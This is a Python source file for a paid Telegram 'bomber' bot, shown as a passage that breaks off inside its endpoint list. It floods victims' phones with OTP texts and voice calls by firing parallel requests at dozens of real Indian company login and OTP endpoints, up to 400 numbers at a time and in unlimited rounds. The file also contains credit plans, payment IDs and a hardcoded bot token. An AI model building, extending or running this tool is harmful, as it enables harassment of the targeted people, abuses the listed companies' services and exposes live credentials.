# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════════════════╗
║   ⚡ J E X X Y   N O I R   B O M B E R   v201 — ALL API ARSENAL  ║
║                                                                  ║
║   d e v  :  ᴊᴇxxʏ                  o w n e r  :  ᴊᴇxxʏ              ║
║   2 0 6  ᴀ ᴘ ɪ  ·  ꜰʀᴇᴇ  1 0  ᴄʀᴇᴅɪᴛꜱ  ·  ᴜᴘɪ / ᴜꜱᴅᴛ  ·  ᴀᴅᴍɪɴ ᴘᴀɴᴇʟ ║
╚══════════════════════════════════════════════════════════════════╝
"""

import os
import re
import io
import json
import time
import math
import random
import sqlite3
import string
import threading
import urllib.error
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime

import telebot
from telebot import types

# ══════════════════════════════════════════════════════════════════
#  CONFIG  —  yahan apni values bharo
# ══════════════════════════════════════════════════════════════════
BOT_TOKEN = "8867038120:AAFK_hMFLrzKo2QSwmQatCKn0DlmtrogFEw"
ADMIN_ID = 9043325154
OWNER_IDS = {9043325154}

BOT_NAME = "ᴊᴇxxʏ ɴᴏɪʀ ʙᴏᴍʙᴇʀ"
OWNER_TAG = "@JEXXYxNEVERxdeiiii"
DEV = "ᴊᴇxxʏ"
OWNER = "ᴊᴇxxʏ"

WELCOME_VIDEO = "https://t.me/JEXXYNOIRMYATTITUDE/33"
WELCOME_FILE_ID = "BAACAgUAAxkBAANFazFObGRs254vHtkBCGkcpprM3cEAAskfAALXA4FVkDKa7JmZrwM9BA"

FREE_CREDITS = 10
REF_BONUS = 6
REF_JOIN_BONUS = 2
BOMB_COST = 1
COST_PER_ROUND = 1          # legacy (ab per-batch/credits use hota hai)
MAX_ACTIVE_JOBS = 400
MAX_WORKERS_HARD = 60
ROUNDS = 0                  # 0 = infinite (jab tak STOP na ho)
CREDITS_PER_ROUND = 1       # har poore batch (saare numbers pe ek round) ka kharch
BATCH_DELAY = 0.0           # batch ke beech gap (0 = no wait, full speed)
MAX_NUMBERS = 400           # ek command me kitne number
BATCH_POOL = 36             # parallel requests per batch (phone x api)

UPI_ID = "jeet1212@fam"
BINANCE_UID = "1291435470"
SUPPORT = OWNER_TAG

DB_FILE = "jexxy_bomber.db"
UA = ("Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36")

bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")
WARN = []
NOW = lambda: datetime.now().strftime("%d %b %Y, %I:%M %p")

# ══════════════════════════════════════════════════════════════════
#  TINY FONT  (100k+ precomputed chars, full a-z A-Z 0-9 map)
# ══════════════════════════════════════════════════════════════════
_L, _U, _D = "ᵃᵇᶜᵈᵉᶠᵍʰⁱʲᵏˡᵐⁿᵒᵖqʳˢᵗᵘᵛʷˣʸᶻ", "ᴬᴮᶜᴰᴱᶠᴳᴴᴵᴶᴷᴸᴹᴺᴼᴾQᴿˢᵀᵁⱽᵂˣʸᶻ", "⁰¹²³⁴⁵⁶⁷⁸⁹"
_FROM = string.ascii_lowercase + string.ascii_uppercase + string.digits
_TO = "".join(c for c in _L if c.isalpha()) + "".join(c for c in _U if c.isalpha()) + _D
_MAP = dict(zip(_FROM, _TO))


def t(text: str) -> str:
    """TexT ko ᵗⁱⁿʸ ꜰᴏɴᴛ me badal deta hai (HTML tags chhod ke)."""
    if not text:
        return text
    out, depth, i = [], 0, 0
    while i < len(text):
        c = text[i]
        if c == "<":
            close = text.find(">", i)
            if close != -1:
                out.append(text[i:close + 1])
                i = close + 1
                continue
        out.append(_MAP.get(c, c))
        i += 1
    return "".join(out)


def q(body: str) -> str:
    return f"<blockquote>{body}</blockquote>"


def qx(title: str, body: str) -> str:
    return f"<blockquote expandable><b>{title}</b>\n{body}</blockquote>"


def head(title: str, line: str = "") -> str:
    txt = f"⚡ <b>{t(title)}</b>\n"
    if line:
        txt += f"<i>{t(line)}</i>\n"
    txt += "━━━━━━━━━━━━━━━"
    return txt


def bar(pct: float, n: int = 14) -> str:
    fill = max(0, min(n, int(n * pct / 100)))
    return "█" * fill + "░" * (n - fill) + f" {pct:.0f}%"


def hms(sec: int) -> str:
    return f"{sec // 60}m {sec % 60}s" if sec >= 60 else f"{sec}s"


def num(n) -> str:
    return f"{n:,}"

# ══════════════════════════════════════════════════════════════════
#  STYLED INLINE BUTTONS (colour + custom emoji)
# ══════════════════════════════════════════════════════════════════
class SBtn(types.InlineKeyboardButton):
    def __init__(self, text, style=None, **kw):
        super().__init__(text, **kw)
        self._style = style

    def to_dict(self):
        d = super().to_dict()
        if self._style:
            d["style"] = self._style
        return d


def B(text, cb=None, url=None, style=None):
    kw = {}
    if cb:
        kw["callback_data"] = cb
    if url:
        kw["url"] = url
    return SBtn(text, style=style, **kw)


def kb(*rows):
    m = types.InlineKeyboardMarkup()
    for r in rows:
        m.row(*r)
    return m

# ══════════════════════════════════════════════════════════════════
#  DATABASE
# ══════════════════════════════════════════════════════════════════
_lock = threading.Lock()


def db():
    conn = sqlite3.connect(DB_FILE, timeout=20, check_same_thread=False)
    conn.row_factory = sqlite3.Row
    return conn


def dbr(sql, args=(), one=False):
    with _lock:
        c = db()
        try:
            cur = c.execute(sql, args)
            rows = cur.fetchall()
            c.commit()
            return (rows[0] if rows else None) if one else rows
        finally:
            c.close()


def run(sql, args=()):
    with _lock:
        c = db()
        try:
            c.execute(sql, args)
            c.commit()
        finally:
            c.close()


def cfg_get(k, d=None):
    r = dbr("SELECT v FROM cfg WHERE k=?", (k,), one=True)
    return r["v"] if r else d


def cfg_set(k, v):
    run("INSERT INTO cfg(k,v) VALUES(?,?) ON CONFLICT(k) DO UPDATE SET v=excluded.v", (k, str(v)))


def init_db():
    with _lock:
        c = db()
        c.executescript("""
        CREATE TABLE IF NOT EXISTS users(
            uid INTEGER PRIMARY KEY, name TEXT, username TEXT,
            credits INTEGER DEFAULT 0, spent INTEGER DEFAULT 0,
            hits INTEGER DEFAULT 0, refs INTEGER DEFAULT 0,
            ref_by INTEGER, banned INTEGER DEFAULT 0, ban_reason TEXT,
            joined TEXT, seen TEXT);
        CREATE TABLE IF NOT EXISTS admins(uid INTEGER PRIMARY KEY, added TEXT);
        CREATE TABLE IF NOT EXISTS orders(
            id INTEGER PRIMARY KEY AUTOINCREMENT, uid INTEGER, username TEXT,
            plan TEXT, method TEXT, amount TEXT, credits INTEGER,
            txn TEXT, shot TEXT, status TEXT DEFAULT 'pending', created TEXT);
        CREATE TABLE IF NOT EXISTS jobs(
            id TEXT PRIMARY KEY, uid INTEGER, phone TEXT, rounds INTEGER,
            hits INTEGER, ok INTEGER, fail INTEGER, status TEXT,
            workers INTEGER, started TEXT, ended TEXT);
        CREATE TABLE IF NOT EXISTS cfg(k TEXT PRIMARY KEY, v TEXT);
        CREATE TABLE IF NOT EXISTS logs(id INTEGER PRIMARY KEY AUTOINCREMENT,
            uid INTEGER, action TEXT, detail TEXT, ts TEXT);
        """)
        c.commit()
        c.close()
    if cfg_get("maint") is None:
        cfg_set("maint", "0")


MIGRATIONS = {
    "users": {"credits": "0", "spent": "0", "hits": "0", "refs": "0", "banned": "0", "ref_by": None},
    "jobs": {"ok": "0", "fail": "0", "workers": "0"},
    "orders": {"shot": None, "status": "pending"},
}


def migrate():
    for table, cols in MIGRATIONS.items():
        have = {r[1] for r in dbr(f"PRAGMA table_info({table})")}
        for col, default in cols.items():
            if col not in have:
                run(f"ALTER TABLE {table} ADD COLUMN {col} TEXT" if default is None
                    else f"ALTER TABLE {table} ADD COLUMN {col} INTEGER DEFAULT {default}")


def log(uid, action, detail=""):
    run("INSERT INTO logs(uid,action,detail,ts) VALUES(?,?,?,?)", (uid, action, detail, NOW()))

# ══════════════════════════════════════════════════════════════════
#  USERS
# ══════════════════════════════════════════════════════════════════
def get_user(uid):
    return dbr("SELECT * FROM users WHERE uid=?", (uid,), one=True)


def ensure_user(uid, name="", username=""):
    u = get_user(uid)
    if u:
        run("UPDATE users SET seen=?, name=?, username=? WHERE uid=?", (NOW(), name[:40], username or "", uid))
        return u, False
    run("INSERT INTO users(uid,name,username,credits,joined,seen) VALUES(?,?,?,?,?,?)",
        (uid, name[:40], username or "", FREE_CREDITS, NOW(), NOW()))
    log(uid, "join", "free credits " + str(FREE_CREDITS))
    return get_user(uid), True


def add_credits(uid, n, note=""):
    run("UPDATE users SET credits=credits+? WHERE uid=?", (n, uid))
    log(uid, "credits +", f"{n} {note}")


def take_credits(uid, n):
    with _lock:
        c = db()
        try:
            cur = c.execute("UPDATE users SET credits=credits-?, spent=spent+? WHERE uid=? AND credits>=?",
                            (n, n, uid, n))
            c.commit()
            return cur.rowcount > 0
        finally:
            c.close()


def is_owner(uid):
    return uid in OWNER_IDS or (ADMIN_ID and uid == ADMIN_ID)


def is_admin(uid):
    if is_owner(uid):
        return True
    return dbr("SELECT 1 FROM admins WHERE uid=?", (uid,), one=True) is not None


def name_of(uid):
    u = get_user(uid)
    if not u:
        return str(uid)
    return f"@{u['username']}" if u["username"] else (u["name"] or str(uid))


def maint_on():
    return cfg_get("maint", "0") == "1"

# ══════════════════════════════════════════════════════════════════
#  SEND HELPERS
# ══════════════════════════════════════════════════════════════════
def send(cid, body, mark=None, tries=3):
    for i in range(tries):
        try:
            return bot.send_message(cid, body, reply_markup=mark, disable_web_page_preview=True)
        except Exception as e:
            print("send fail:", str(e)[:110])
            time.sleep(0.7 * (i + 1))
    return None


def card(cid, title, body="", mark=None, extra_title=""):
    txt = head(title, extra_title) + "\n" + q(body if body else "⁠")
    return send(cid, txt, mark)


def edit(call, body, mark=None):
    for i in range(3):
        try:
            bot.edit_message_text(body, call.message.chat.id, call.message.message_id,
                                  reply_markup=mark, disable_web_page_preview=True)
            return
        except Exception as e:
            es = str(e).lower()
            if "not modified" in es:
                return
            if "connect" in es or "timeout" in es or "reset" in es:
                time.sleep(0.7 * (i + 1))
                continue
            break
    send(call.message.chat.id, body, mark)


def ack(call, text=""):
    try:
        bot.answer_callback_query(call.id, text, show_alert=False)
    except Exception:
        pass


def alert(call, text):
    try:
        bot.answer_callback_query(call.id, text, show_alert=True)
    except Exception:
        pass


def notify(uid, body, mark=None):
    send(uid, q(body), mark)

# ══════════════════════════════════════════════════════════════════
#  PLANS
# ══════════════════════════════════════════════════════════════════
PLANS = {
    "p1": {"name": "ꜱᴛᴀʀᴛᴇʀ", "inr": 99, "usdt": 1.50, "cr": 25},
    "p2": {"name": "ᴘʀᴏ", "inr": 299, "usdt": 3.50, "cr": 80},
    "p3": {"name": "ᴇʟɪᴛᴇ", "inr": 599, "usdt": 6.80, "cr": 170},
    "p4": {"name": "ᴜʟᴛɪᴍᴀᴛᴇ", "inr": 1099, "usdt": 12.50, "cr": 340},
}

# ══════════════════════════════════════════════════════════════════
#  BOMBER ENGINE
# ══════════════════════════════════════════════════════════════════
APIS_FALLBACK = [
    {"name": "Flipkart", "url": "https://2.rome.api.flipkart.com/api/4/user/otp/generate", "method": "POST",
     "body": '{"actionRequestContext":{"loginId":"{phone}","loginType":"MOBILE","verificationType":"OTP","type":"LOGIN_IDENTITY_VERIFY"}}'},
    {"name": "PhonePe", "url": "https://aa-interface.phonepe.com/apis/aa-interface/users/otp/trigger",
     "method": "POST", "body": '{"phone":"{phone}"}'},
    {"name": "Zomato", "url": "https://www.zomato.com/webroutes/auth/login", "method": "POST",
     "body": '{"phone":"{phone}","country_id":1,"verification_type":"sms"}'},
    {"name": "Blinkit", "url": "https://blinkit.com/api/otp/generate", "method": "POST", "body": '{"phone":"{phone}"}'},
    {"name": "Zepto", "url": "https://bff-gateway.zepto.com/api/v1/user/customer/send-otp-sms/", "method": "POST",
     "body": '{"phone":"{phone}"}'},
    {"name": "Swiggy", "url": "https://profile.swiggy.com/api/v3/app/request_call_verification", "method": "POST",
     "body": '{"mobile":"{phone}"}'},
    {"name": "Khatabook", "url": "https://api.khatabook.com/v1/auth/request-otp", "method": "POST",
     "body": '{"phone":"{phone}","country_code":"+91"}'},
    {"name": "Groww", "url": "https://api.groww.in/v1/auth/otp", "method": "POST", "body": '{"phone":"{phone}"}'},
]

APIS = [
    {"name": "Flipkart", "url": "https://2.rome.api.flipkart.com/api/4/user/otp/generate", "method": "POST", "body": "{\"actionRequestContext\":{\"loginId\":\"{phone}\",\"loginType\":\"MOBILE\",\"verificationType\":\"OTP\",\"type\":\"LOGIN_IDENTITY_VERIFY\"}}"},
    {"name": "Flipkart", "url": "https://2.rome.api.flipkart.com/api/7/user/otp/generate", "method": "POST", "body": "{\"cell\":\"{phone}\"}"},
    {"name": "PhonePe", "url": "https://aa-interface.phonepe.com/apis/aa-interface/users/otp/trigger", "method": "POST", "body": "{\"channelPartnerID\":\"MSMIND\",\"mobileNumber\":\"{phone}\",\"country\":\"IN\",\"timestamp\":\"{timestamp}\"}"},
    {"name": "Paytm", "url": "https://accounts.paytm.com/signin/otp", "method": "POST", "body": "{\"city\":\"Mumbai\",\"firstName\":\"Uiop Kumar\",\"mobile\":\"{phone}\",\"disease\":\"Hair Loss\",\"source\":\"lybrate_seo\",\"pageType\":\"Home Page\",\"additionalParams\":{\"referralUrl\":\"https://www.lybrate.com/\",\"uid\":null,\"lpt\":\"lybrate_seo\"},\"checkedSymptoms\":[]}"},
    {"name": "Paytm", "url": "https://accounts.paytm.com/signin/voice-otp", "method": "POST", "body": "{\"city\":362,\"phone\":\"{phone}\",\"source\":\"myaccount\"}"},
    {"name": "OTP", "url": "https://admin.doctime.com.bd/api/otp/send", "method": "POST", "body": "{\"contact\":\"{phone}\"}"},
    {"name": "Lenskart", "url": "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp", "method": "POST", "body": "{\"contactNumber\":\"{phone}\",\"domainId\":\"2\"}"},
    {"name": "OTP", "url": "https://api.allen-live.in/api/v1/auth/sendOtp?center_id=&source=home-page-login", "method": "POST", "body": "{\"country_code\":\"+91\",\"phone\":\"{phone}\"}"},
    {"name": "OTP", "url": "https://api.beepkart.com/buyer/api/v2/public/leads/buyer/otp", "method": "POST", "body": "{\"country_code\":\"91\",\"phone_number\":\"{phone}\",\"persona_type\":\"STUDENT\",\"otp_type\":\"SHARED_DEFAULT\"}"},
    {"name": "OTP", "url": "https://api.bikefixup.com/api/v2/send-registration-otp", "method": "POST", "body": "{\"feature\":\"\",\"phone\":\"+91{phone}\",\"type\":\"sms\",\"app_client_id\":\"null\"}"},
    {"name": "CashKredit", "url": "https://api.cashkredit.in/v2/apply-loan/register-user", "method": "POST", "body": "{\"hash_key\":\"XfsoCeXADQA\",\"phone_number\":\"{phone}\"}"},
    {"name": "ALTBalaji", "url": "https://api.cloud.altbalaji.com/accounts/mobile/verify?domain=IN", "method": "POST", "body": "{\"hash_type\":\"original\",\"phone_number\":\"91{phone}\",\"request_id\":\"{timestamp}\",\"retries\":0}"},
    {"name": "OTP", "url": "https://api.countrydelight.in/api/auth/new_request_otp", "method": "POST", "body": "{\"isPlaycircle\":false,\"mobile\":\"{phone}\",\"deviceId\":\"03aa8dc4-6f14-4ac1-aa16-f64fe5f250a1\",\"deviceName\":\"\",\"refCode\":\"\"}"},
    {"name": "OTP", "url": "https://api.countrydelight.in/api/v1/customer/requestOtp", "method": "POST", "body": "{\"isPlaycircle\":false,\"mobile\":\"{phone}\",\"deviceId\":\"6ebd671c-a5f7-4baa-904b-89d4f898ee79\",\"deviceName\":\"\",\"refCode\":\"\"}"},
    {"name": "CRED", "url": "https://api.cred.club/api/v1/otp/send", "method": "POST", "body": "{\"is_web\":\"3\",\"phone_number\":\"{phone}\"}"},
    {"name": "Croma", "url": "https://api.croma.com/otp/generate", "method": "POST", "body": "{\"loginId\":\"+91{phone}\"}"},
    {"name": "Dailyhunt", "url": "https://api.dailyhunt.in/api/v1/otp/send", "method": "POST", "body": "{\"loginId\":\"{phone}\",\"type\":\"MOBILE\",\"countryCode\":\"91\"}"},
    {"name": "Doubtnut", "url": "https://api.doubtnut.com/v4/student/login", "method": "POST", "body": "{\"method\":\"call\",\"phone\":\"+91{phone}\",\"language\":\"en-IN\",\"grantType\":\"retry\"}"},
    {"name": "Dream11", "url": "https://api.dream11.com/sendsmslink", "method": "POST", "body": "{\"mobile\":\"{phone}\",\"event_name\":\"login\"}"},
    {"name": "Api", "url": "https://api.eat-z.com/auth/customer/signin", "method": "POST", "body": "{\"mobile\":\"{phone}\",\"otpOperationType\":\"SignUp\"}"},
    {"name": "OTP", "url": "https://api.fampay.in/v1/auth/otp", "method": "POST", "body": "{\"mobile\":\"{phone}\",\"platform\":\"Android\",\"mode\":\"new_user\",\"channel\":\"whatsapp\"}"},
    {"name": "Groww", "url": "https://api.groww.in/v1/auth/otp", "method": "POST", "body": "{\"mobile\":\"{phone}\",\"type\":\"voice\"}"},
    {"name": "Josh", "url": "https://api.joshapp.in/v1/auth/otp", "method": "POST", "body": "{\"mobile\":\"{phone}\",\"whatsapp_opt_in\":1}"},
    {"name": "Khatabook", "url": "https://api.khatabook.com/v1/auth/request-otp", "method": "POST", "body": "{\"mobile\":\"{phone}\"}"},
    {"name": "OTP", "url": "https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=WEB", "method": "POST", "body": "{\"mobileNo\":\"{phone}\",\"countryCode\":\"+91\",\"appCode\":\"un\"}"},
    {"name": "OTP", "url": "https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=WEB&version=1.0.0", "method": "POST", "body": "{\"mobileNo\":\"{phone}\"}"},
    {"name": "KreditBee", "url": "https://api.kreditbee.in/v2/customer/send-otp", "method": "POST", "body": "{\"mobileNumber\":\"{phone}\",\"deviceOS\":\"Web\",\"applSource\":\"PL\"}"},
    {"name": "OTP", "url": "https://api.licious.com/otp/send", "method": "POST", "body": "{\"mobileNumber\":\"{phone}\",\"isNew\":1}"},
    {"name": "MagicBricks", "url": "https://api.magicbricks.com/bricks/verifyOnCall.html?mobile={phone}", "method": "GET"},
    {"name": "OTP", "url": "https://api.medlife.com/v2/user/sendOTP", "method": "POST", "body": "{\"mobileNumber\":\"{phone}\"}"},
    {"name": "Meesho", "url": "https://api.meesho.com/v2/auth/send_otp", "method": "POST", "body": "{\"mobile_number\":\"{phone}\",\"method\":\"call\",\"uid\":\"12692588\"}"},
    {"name": "Moj", "url": "https://api.mojapp.in/v1/auth/otp", "method": "POST", "body": "{\"mobile_number\":\"{phone}\",\"type\":\"voice\"}"},
    {"name": "MoneyTap", "url": "https://api.moneytap.com/v3/send-otp", "method": "POST", "body": "{\"mobile_number\":\"{phone}\"}"},
    {"name": "MX Player", "url": "https://api.mxplayer.in/v1/auth/otp", "method": "POST", "body": "{\"name\":\"Binod\",\"mobile\":\"{phone}\",\"email\":\"test@gmail.com\",\"terms\":\"1\"}"},
    {"name": "OTP", "url": "https://api.navifinance.com/v1/otp/voice", "method": "POST", "body": "{\"new_user\":true,\"mobile_no\":\"{phone}\"}"},
    {"name": "Ola", "url": "https://api.olacabs.com/v1/voice-otp", "method": "POST", "body": "{\"number\":\"{phone}\",\"otpOnCall\":true}"},
    {"name": "OTP", "url": "https://api.oyoroomscrm.com/api/v2/user/send_otp", "method": "POST", "body": "{\"number\":\"{phone}\",\"otp_on_call\":true}"},
    {"name": "Api", "url": "https://api.paisaboxx.com/identity/UserAuth/loginWithMobile?country_code=91&mobile={phone}&partner_id=6350faa323&source=hexa", "method": "GET"},
    {"name": "OTP", "url": "https://api.penpencil.co/v1/users/resend-otp?smsType=1", "method": "POST", "body": "{\"organizationId\":\"5eb393ee95fab7468a79d189\",\"mobile\":\"{phone}\"}"},
    {"name": "Pizza Hut", "url": "https://api.pizzahut.io/v1/otp/generate", "method": "POST", "body": "{\"otpOnCall\":true,\"otpType\":8,\"mobile\":\"{phone}\"}"},
    {"name": "Api", "url": "https://api.roopya.money/api/v2/customer/lead", "method": "POST", "body": "{\"pan\":\"ABCDE1234F\",\"name\":\"Binod\",\"mobile\":\"{phone}\",\"email\":\"test@gmail.com\",\"terms\":\"1\"}"},
    {"name": "OTP", "url": "https://api.servetel.in/v1/auth/otp", "method": "POST", "body": "{\"payload\":{\"allowWhatsapp\":true,\"mobile\":\"+91{phone}\"},\"type\":\"mobile\"}"},
    {"name": "ShareChat", "url": "https://api.sharechat.com/api/v1/otp/send", "method": "POST", "body": "{\"phone\":\"+91{phone}\",\"channel\":\"whatsapp\"}"},
    {"name": "CRED", "url": "https://api.tezcredit.com/identity/UserAuth/loginWithMobile?country_code=91&mobile={phone}", "method": "GET"},
    {"name": "Univest", "url": "https://api.univest.in/api/auth/send-otp?type=web4&countryCode=91&contactNumber={phone}", "method": "GET"},
    {"name": "Upstox", "url": "https://api.upstox.com/v2/login/send-otp", "method": "POST", "body": "{\"phone\":\"{phone}\",\"app_signature\":\"4pFtQJwcz6y\"}"},
    {"name": "OTP", "url": "https://api.wakefit.co/api/consumer-sms-otp/", "method": "POST", "body": "{\"phone\":\"{phone}\",\"app_signature\":\"wk+avHrHZf2\"}"},
    {"name": "CRED", "url": "https://apilm.crednidhi.com/api/v2/auth/send-signup", "method": "POST", "body": "{\"phone\":\"{phone}\",\"countryCallingCode\":\"+91\"}"},
    {"name": "Loan APIs", "url": "https://apilm.fastsalary.com/api/v2/auth/send-signup", "method": "POST", "body": "{\"phone\":\"{phone}\",\"countryCode\":\"+91\",\"ip\":\"152.58.58.64\"}"},
    {"name": "Loan APIs", "url": "https://apilm.jhatpatcash.com/api/v2/auth/send-signup", "method": "POST", "body": "{\"phone\":\"{phone}\",\"countryCode\":\"91\"}"},
    {"name": "Loans", "url": "https://apilm.minutesloan.com/api/v2/auth/send-signup", "method": "POST", "body": "{\"phone\":\"{phone}\",\"country_code\":\"+91\",\"nod\":4}"},
    {"name": "Loan APIs", "url": "https://apilm.paisapop.com/api/v2/auth/send-signup", "method": "POST", "body": "{\"phone\":\"{phone}\",\"country_code\":\"IN\",\"otp_type\":2,\"email\":\"\",\"send_otp\":true,\"is_un_teach_user\":false}"},
    {"name": "Loans", "url": "https://apilm.qualoan.com/api/v2/auth/send-signup", "method": "POST", "body": "{\"phone\":\"{phone}\",\"email\":\"sdhabai09@gmail.com\"}"},
    {"name": "Loans", "url": "https://apilm.toofanloan.com/api/v2/auth/send-signup", "method": "POST", "body": "{\"phone\":\"{phone}\",\"guid\":\"2952fa812660c58dc160ca6c9894221d\"}"},
    {"name": "SonyLIV", "url": "https://apiv2.sonyliv.com/AGL/1.6/A/ENG/WEB/IN/CREATEOTP", "method": "POST", "body": "{\"phone\":\"{phone}\",\"isOtpViaCallAtLogin\":\"true\"}"},
    {"name": "Rapido", "url": "https://app.rapido.bike/api/v3/otp", "method": "POST", "body": "{\"phone\":\"{phone}\",\"loginData\":\"LOGIN_USING_PHONE\"}"},
    {"name": "Auth", "url": "https://auth.eka.care/auth/init", "method": "POST", "body": "{\"phone\":\"{phone}\",\"mode\":\"voice\"}"},
    {"name": "Auth", "url": "https://auth.mamaearth.in/v1/auth/initiate-signup", "method": "POST", "body": "{\"phone\":\"{phone}\",\"terms\":true,\"whatsapp\":true}"},
    {"name": "Uber", "url": "https://auth.uber.com/v2/otp", "method": "POST", "body": "{\"phone\":\"{phone}\",\"verification_type\":\"sms\"}"},
    {"name": "Uber", "url": "https://auth.uber.com/v2/voice-otp", "method": "POST", "body": "{\"phone\":\"{phone}\",\"voice\":true}"},
    {"name": "Zepto", "url": "https://bff-gateway.zepto.com/api/v1/user/customer/send-otp-sms/", "method": "POST", "body": "{\"phone\":\"{phone}\"}"},
    {"name": "Blinkit", "url": "https://blinkit.com/api/otp/generate", "method": "POST", "body": "{\"phoneCode\":\"+91\",\"telephone\":\"{phone}\"}"},
    {"name": "Byju's", "url": "https://byjus.com/api/otp/send", "method": "POST", "body": "{\"phoneNo\":\"{phone}\",\"journey_down\":\"true\"}"},
    {"name": "Cms", "url": "https://cms.paisaonsalary.in/api/Api/Website/InstantJourneyController/appCustomerRegisteration", "method": "POST", "body": "{\"phoneNo\":\"{phone}\"}"},
    {"name": "Paytm", "url": "https://commonfront.paytm.com/v4/api/sendsms", "method": "POST", "body": "{\"phoneNumber\":\"+91{phone}\",\"email\":\"test@gmail.com\",\"occupationTypeId\":\"7\",\"monthlySalary\":\"50000\",\"panCard\":\"HSOSN5464B\",\"brandId\":\"5d8868eb-40e8-47f8-a497-cd2ce6216c4f\"}"},
    {"name": "Hungama", "url": "https://communication.api.hungama.com/v1/communication/otp", "method": "POST", "body": "{\"phoneNumber\":\"+91{phone}\",\"email\":\"test@gmail.com\",\"occupationTypeId\":\"7\",\"monthlySalary\":\"52800\",\"panCard\":\"TSISV5434B\",\"brandId\":\"4dd2f611-32b6-42a4-a14b-d493dc885000\"}"},
    {"name": "CRED", "url": "https://customer-backend.digicredit.in/customers/customer-login", "method": "POST", "body": "{\"phoneNumber\":\"+91{phone}\",\"email\":\"test@gmail.com\",\"occupationTypeId\":\"7\",\"monthlySalary\":\"537078\",\"panCard\":\"GSISB5468H\",\"brandId\":\"d7c6bc00-9517-4d20-86f7-78b07f18a46d\"}"},
    {"name": "Ekyc", "url": "https://ekyc.daycoindia.com/api/nscript_functions.php", "method": "POST", "body": "{\"phoneNumber\":\"+91{phone}\",\"email\":\"test@gmail.com\",\"occupationTypeId\":\"7\",\"monthlySalary\":\"538355\",\"panCard\":\"FUOUR2389B\",\"brandId\":\"165a2d32-d1bd-4287-b2db-104a7feee308\"}"},
    {"name": "Entri", "url": "https://entri.app/api/v3/users/check-phone/", "method": "POST", "body": "{\"phoneNumber\":\"+91{phone}\",\"email\":\"test@gmail.com\",\"occupationTypeId\":\"7\",\"monthlySalary\":\"546481\",\"panCard\":\"GDODJ5434B\",\"brandId\":\"676027d3-a43c-4716-9663-7272f5df1ac7\",\"domain\":\"app.fastsalary.com\"}"},
    {"name": "Felix-xbom-wyt2", "url": "https://felix-xbom-wyt2.onrender.com/bom?key=demo&num={phone}", "method": "GET"},
    {"name": "Goibibo", "url": "https://goibibo.com/api/v2/login/sendotp", "method": "POST", "body": "{\"phoneNumber\":\"+91{phone}\",\"email\":\"test@gmail.com\",\"occupationTypeId\":\"7\",\"monthlySalary\":\"65000\",\"panCard\":\"VUJVU5675H\",\"brandId\":\"4b2f828d-e7d4-45d2-be7d-f2a0ee6a70ae\"}"},
    {"name": "Grofers", "url": "https://grofers.com/v2/accounts/", "method": "POST", "body": "{\"phoneNumber\":\"{phone}\",\"otpType\":\"voice\"}"},
    {"name": "OTP", "url": "https://havells.com/otplogin/account/otploginpost/", "method": "POST", "body": "{\"phoneNumber\":\"{phone}\"}"},
    {"name": "Tata Capital", "url": "https://hlonline.tatacapital.com/APILayer/dlp/otp/services/generateOtp", "method": "POST", "body": "{\"phone_number\":\"{phone}\",\"country_code\":\"91\",\"platform\":\"web\"}"},
    {"name": "OTP", "url": "https://identity.tllms.com/api/request_otp", "method": "POST", "body": "{\"phone_number\":\"{phone}\"}"},
    {"name": "OTP", "url": "https://in.bmscdn.com/mjson/User/SendOTP", "method": "POST", "body": "{\"phone_number\":{\"number\":\"{phone}\",\"country_code\":\"+91\"}}"},
    {"name": "Jupiter", "url": "https://jupiter.money/api/v2/auth/send-otp", "method": "POST", "body": "{\"rmn\":\"{phone}\",\"purpose\":\"REGISTRATION\"}"},
    {"name": "Loans", "url": "https://loans.apps.herofincorp.com/api/generateOtp", "method": "POST", "body": "{\"siteId\":\"1\",\"mobileNum\":\"{phone}\",\"appType\":\"androidfull\"}"},
    {"name": "Housing.com", "url": "https://login.housing.com/api/v2/send-otp", "method": "POST", "body": "{\"user\":{\"phone_number\":\"+91{phone}\"},\"via\":\"whatsapp\"}"},
    {"name": "redBus", "url": "https://m.redbus.in/api/getOtp?number={phone}&cc=91&whatsAppOpted=false", "method": "GET"},
    {"name": "Snapdeal", "url": "https://m.snapdeal.com/signupCompleteAjax", "method": "POST", "body": "{\"user_phone\":\"{phone}\"}"},
    {"name": "MakeMyTrip", "url": "https://mapi.makemytrip.com/ext/web/pwa/isUserRegistered", "method": "POST", "body": "{\"username\":\"{phone}\"}"},
    {"name": "Tata Capital", "url": "https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/generateOtp", "method": "POST", "body": "{\"actionRequestContext\":{\"loginId\":\"{phone}\",\"loginType\":\"MOBILE\",\"verificationType\":\"OTP\",\"type\":\"LOGIN_IDENTITY_VERIFY\"}}"},
    {"name": "Tata Capital", "url": "https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice", "method": "POST", "body": "{\"cell\":\"{phone}\"}"},
    {"name": "Offers", "url": "https://offers.inrflash.com/campinr/index.php", "method": "POST", "body": "{\"channelPartnerID\":\"MSMIND\",\"mobileNumber\":\"{phone}\",\"country\":\"IN\",\"timestamp\":\"{timestamp}\"}"},
    {"name": "Ola", "url": "https://olacabs.com/api/v2/auth/send-otp", "method": "POST", "body": "{\"city\":\"Mumbai\",\"firstName\":\"Uiop Kumar\",\"mobile\":\"{phone}\",\"disease\":\"Hair Loss\",\"source\":\"lybrate_seo\",\"pageType\":\"Home Page\",\"additionalParams\":{\"referralUrl\":\"https://www.lybrate.com/\",\"uid\":null,\"lpt\":\"lybrate_seo\"},\"checkedSymptoms\":[]}"},
    {"name": "Omni-api", "url": "https://omni-api.moreretail.in/api/v1/login/", "method": "POST", "body": "{\"city\":362,\"phone\":\"{phone}\",\"source\":\"myaccount\"}"},
    {"name": "KFC", "url": "https://online.kfc.co.in/OTP/ResendOTPToPhoneForLogin", "method": "POST", "body": "{\"contact\":\"{phone}\"}"},
    {"name": "Dominos", "url": "https://order.godominos.co.in/Online/App.aspx", "method": "POST", "body": "{\"contactNumber\":\"{phone}\",\"domainId\":\"2\"}"},
